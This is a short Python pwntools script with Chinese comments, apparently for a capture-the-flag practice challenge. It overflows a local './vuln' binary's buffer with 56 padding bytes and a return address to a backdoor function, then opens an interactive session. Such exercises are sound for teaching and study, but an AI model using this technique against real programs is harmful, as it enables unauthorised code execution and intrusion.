from pwn import *

# 本地测试：启动本地的漏洞程序（替换为你的程序路径，如./vuln）
p = process('./vuln')  # 假设漏洞程序名为vuln，与脚本在同一目录

# 构建payload（和远程测试的payload完全一致）
payload = b'A' * 56 + p64(0x400751)  # 偏移量和后门地址根据实际情况调整

# 发送payload（如果程序有输入提示，先等待提示）
# p.recvuntil("请输入内容:")  # 根据程序实际提示修改
p.sendline(payload)

# 进入交互模式，查看程序输出
p.interactive()